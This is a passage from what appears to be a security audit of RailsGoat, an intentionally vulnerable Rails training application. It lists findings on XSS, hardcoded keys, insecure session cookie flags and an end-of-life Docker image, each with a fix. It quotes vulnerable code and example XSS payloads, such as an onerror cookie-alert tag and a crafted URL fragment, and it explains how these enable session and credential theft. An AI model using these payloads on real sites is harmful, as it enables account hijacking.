- **Explanation**: `current_user.first_name` is user-supplied data (set at registration / account settings). Calling `.html_safe` marks it as trusted and bypasses ERB's automatic HTML escaping, so any HTML or JavaScript stored in the first name is injected verbatim into the page markup. An attacker who registers (or updates their profile) with a first name such as `<img src=x onerror=alert(document.cookie)>` gets that payload rendered raw inside the header, which is included in the layout on every authenticated page. Since the header is part of the shared layout, the payload executes in the victim's browser session wherever the layout is rendered — enabling session cookie theft, keylogging, or requests to other parts of the application (CSRF-token-bearing actions) under the victim's authentication. If the first name is ever rendered for other viewers (admins, co-users) this becomes a full stored XSS; even as rendered here, it is a persistent script injection sink that defeats Rails' output escaping. The fix is to remove `.html_safe` and let `<%= %>` escape the value.

## app/views/sessions/new.html.erb

### [HIGH] DOM-based XSS via unsanitized `location.hash` written with `document.write`
- **File**: `app/views/sessions/new.html.erb:84-89`
- **CWE**: CWE-79
- **Evidence**:
```
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The fragment portion of the URL is fully attacker-controlled and is decoded with `decodeURIComponent` (which also enables double-encoding to evade naive filters) and then concatenated straight into `document.write` with no sanitization or output encoding. An attacker can send a victim a link such as `https://<site>/sessions/new#lang=<img src=x onerror="...">` and arbitrary JavaScript will execute in the page's origin. Because this executes on the login page, the injected script can overlay a fake login form or hook the existing form's submit event to harvest the victim's email and password, or steal session tokens — a credible credential-theft/phishing vector against authenticated users and victims alike.

## config/initializers/constants.rb

### [HIGH] Hardcoded access-token secret in source code
- **File**: `config/initializers/constants.rb:2`
- **CWE**: CWE-798
- **Evidence**:
```
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"
```
- **Explanation**: The secret used to generate/validate access tokens is hardcoded and committed to the repository. Anyone who obtains the source (leaked repo, ex-employee, CI logs, public exposure of the codebase) learns the token-derivation secret and can offline-verify legitimate tokens and forge valid access tokens, bypassing authentication. Secrets like this must be delivered at runtime via environment variables or a secrets manager, kept out of version control, and rotated on disclosure.

### [MEDIUM] Hardcoded static IV for encryption
- **File**: `config/initializers/constants.rb:4`
- **CWE**: CWE-329
- **Evidence**:
```
RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: A fixed, hardcoded initialization vector is defined and evidently reused for every encryption operation. With CBC mode, a constant IV leaks information: ciphertexts of plaintexts sharing a common prefix are identical, enabling correlation/replay attacks and breaking semantic security. It is also a hardcoded secret (CWE-798), so anyone with repository access gains part of the crypto material. A fresh cryptographically random IV must be generated per encryption operation and stored alongside the ciphertext.

## config/initializers/key.rb

### [HIGH] Hard-coded cryptographic key committed to source
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321
- **Evidence**:
```
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A cryptographic key is hardcoded directly in the source and committed to version control. Any environment where `Rails.env.production?` evaluates to false — including staging deployments, containers run with a non-`production` `RAILS_ENV`, or a misconfigured production host — will use this key for whatever crypto operations reference `KEY` (encryption of sensitive data, token generation, etc.). Since the key is publicly visible in the repository, identical across all installations, and never rotated, anyone with access to the source (public repo, leaked code, CI logs, ex-employees) can decrypt every ciphertext produced with it and forge valid cryptographic material. The key also has extremely low entropy (a repeating `123456789101112` pattern), making it trivially guessable even without source access. The secret must be injected via environment variables or Rails encrypted credentials, per the file's own comments. (Note additionally that the empty `production?` branch means `KEY` is undefined in production, so any code path depending on it either fails at runtime or, worse, falls back to insecure behavior elsewhere.)

## config/initializers/session_store.rb

### [HIGH] Session cookie readable by JavaScript (`httponly: false`)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, so it is accessible to client-side JavaScript via `document.cookie`. Any XSS vulnerability anywhere in the application (stored, reflected, or DOM-based) allows an attacker to exfiltrate the `_railsgoat_session` cookie to an attacker-controlled endpoint and replay it to fully hijack the victim's authenticated session, bypassing the fact that the cookie store itself signs/encrypts the session data. With HttpOnly enabled, the cookie would be shielded from JavaScript and session theft via XSS would be substantially harder.

### [MEDIUM] Session cookie transmitted over plain HTTP (no `secure` flag)
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-614
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session store configuration does not set `secure: true`, so the browser will also send the `_railsgoat_session` cookie over unencrypted HTTP connections. A man-in-the-middle attacker on the same network (e.g., public Wi-Fi, compromised router) who can induce or observe any HTTP request to the application captures the session cookie and uses it to impersonate the victim. Setting `secure: true` (and enforcing HTTPS, e.g., via `config.force_ssl`) restricts the cookie to encrypted transport.

## openshift-configs/Dockerfile

### [MEDIUM] End-of-life Ruby base image with known unpatched CVEs
- **File**: `openshift-configs/Dockerfile:1`
- **CWE**: CWE-1104
- **Evidence**:
```
FROM ruby:2.6.5
```
- **Explanation**: Ruby 2.6.5 (released Nov 2019) is an EOL runtime (Ruby 2.6 support ended April 2022) and is missing fixes for publicly known vulnerabilities in the 2.6 series, including CVE-2022-28739 (heap buffer overrun in `String#to_f`, fixed only in 2.6.10), CVE-2021-41817 (ReDoS in date parsing), CVE-2020-10663 (unsafe object creation in the bundled json gem) and REXML DoS flaws (CVE-2021-28965, CVE-2023-28756). The Debian Buster base also ships an EOL Node.js with unpatched CVEs. Any application code path that parses attacker-controlled dates, XML, JSON, or floats is exposed to these documented, exploitable bugs (DoS, ReDoS, potential memory corruption), and no patch release will ever fix them. The image must be rebuilt on a supported Ruby (and pinned digest).

### [MEDIUM] Container runs as root by default (no USER directive)
- **File**: `openshift-configs/Dockerfile:10`
- **CWE**: CWE-250
- **Evidence**:
```
RUN chgrp -R 0 /myapp \
  && chmod -R g+rwX /myapp
```
- **Explanation**: The Dockerfile ends at line 10 without any `USER` directive, so the image defaults to UID 0. While OpenShift's default SCC overrides this with a random UID, any other runtime (plain `docker run`, Kubernetes without a restricted pod-security policy, CI systems) executes the Rails app, Bundler, and all child processes as root. A single RCE in the application then yields root inside the container, making container escape, kernel-keyed attacks, and tampering with mounted volumes significantly easier. The image should declare a dedicated non-root `USER` as defense in depth.

### [LOW] Application directory made group-writable (root group)
- **File**: `openshift-configs/Dockerfile:10`
- **CWE**: CWE-732
- **Evidence**:
```
  && chmod -R g+rwX /myapp
```
- **Explanation**: `chmod -R g+rwX` grants write access on every application file (source code, `Gemfile`, config, bundled gems under `/myapp`) to group 0 (root group). Under OpenShift the app runs as an arbitrary UID whose only group is 0, so any code-execution primitive in the application — even one that cannot escalate privileges — allows the attacker to rewrite application code, inject malicious gems, or alter configuration, achieving persistence and code injection that survives process restarts. Only runtime-writable paths (e.g., `tmp/`, `log/`, `storage/`) should be made group-writable; application code should be read-only.
